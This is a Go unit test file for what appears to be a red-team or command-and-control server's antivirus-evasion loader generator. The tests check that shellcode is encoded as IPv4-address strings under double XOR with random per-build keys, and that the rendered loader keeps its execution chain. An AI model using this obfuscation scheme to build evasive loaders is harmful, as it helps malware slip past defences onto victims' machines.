package server

// evasion_test.go — unit tests for AV-evasion template rendering: key randomness, encode/decode symmetry, complete template substitution.
import (
	"bytes"
	"fmt"
	"regexp"
	"strings"
	"testing"
)

func TestRenderEvasionLoaderSymmetric(t *testing.T) {
	// A mock PIC (a length that is not a multiple of 4, to exercise the pad)
	pic := []byte{}
	for i := 0; i < 1003; i++ {
		pic = append(pic, byte(i%251))
	}
	for _, tech := range []string{"t1_classic", "t3_sleep"} {
		src, err := renderEvasionLoader(evasionTechniques[tech].Path, pic, `{"server":"1.2.3.4:1"}`)
		if err != nil {
			t.Fatalf("%s: %v", tech, err)
		}
		// Extract the rendered IPv4 data and key, then decode in reverse to verify symmetry
		reData := regexp.MustCompile(`(?s)var _ipv4Data = \[\]string\{(.*?)\n\}`).FindStringSubmatch(src)
		if reData == nil {
			t.Fatalf("%s: _ipv4Data not found after rendering", tech)
		}
		addrs := regexp.MustCompile(`"(\d+\.\d+\.\d+\.\d+)"`).FindAllStringSubmatch(reData[1], -1)
		var enc []byte
		for _, m := range addrs {
			var a, b, c, d int
			if _, err := fmt.Sscanf(m[1], "%d.%d.%d.%d", &a, &b, &c, &d); err != nil {
				t.Fatal(err)
			}
			enc = append(enc, byte(a), byte(b), byte(c), byte(d))
		}
		k1 := extractKey(t, src, "_xorKey1")
		k2 := extractKey(t, src, "_xorKey2")
		// Template doubleXOR: ^k2 first, then ^k1
		out := make([]byte, len(enc))
		for i, bb := range enc {
			out[i] = bb ^ k2[i%32] ^ k1[i%32]
		}
		// The first len(pic)-(pad) bytes must equal the original PIC (padded to a multiple of 4)
		pad := (4 - len(pic)%4) % 4
		want := pic[:len(pic)-pad]
		if !bytes.Equal(out[:len(want)], want) {
			t.Errorf("%s: decode is not symmetric (length enc=%d want=%d)", tech, len(enc), len(want))
		}
		// Key randomness: two renders must use different keys
		src2, err2 := renderEvasionLoader(evasionTechniques[tech].Path, pic, `{"server":"1.2.3.4:1"}`)
		if err2 != nil {
			t.Fatal(err2)
		}
		if extractKey(t, src2, "_xorKey1") == nil || bytes.Equal(extractKey(t, src2, "_xorKey1"), k1) {
			t.Errorf("%s: two renders must produce different keys", tech)
		}
		// The template still has main and an execution chain
		if !strings.Contains(src, "func main()") {
			t.Errorf("%s: main is missing after rendering", tech)
		}
	}
}

func extractKey(t *testing.T, src, name string) []byte {
	m := regexp.MustCompile(`var ` + name + ` = \[\]byte\{([^}]*)\}`).FindStringSubmatch(src)
	if m == nil {
		t.Fatalf("%s is missing", name)
	}
	fields := strings.FieldsFunc(m[1], func(r rune) bool { return r == ',' || r == ' ' })
	out := make([]byte, 0, 32)
	for _, f := range fields {
		if f == "" {
			continue
		}
		var v int64
		s := strings.TrimPrefix(f, "0x")
		if _, err := fmt.Sscanf(s, "%x", &v); err != nil {
			t.Fatalf("%s parsing %q: %v", name, f, err)
		}
		out = append(out, byte(v))
	}
	if len(out) != 32 {
		t.Fatalf("%s length %d != 32", name, len(out))
	}
	return out
}
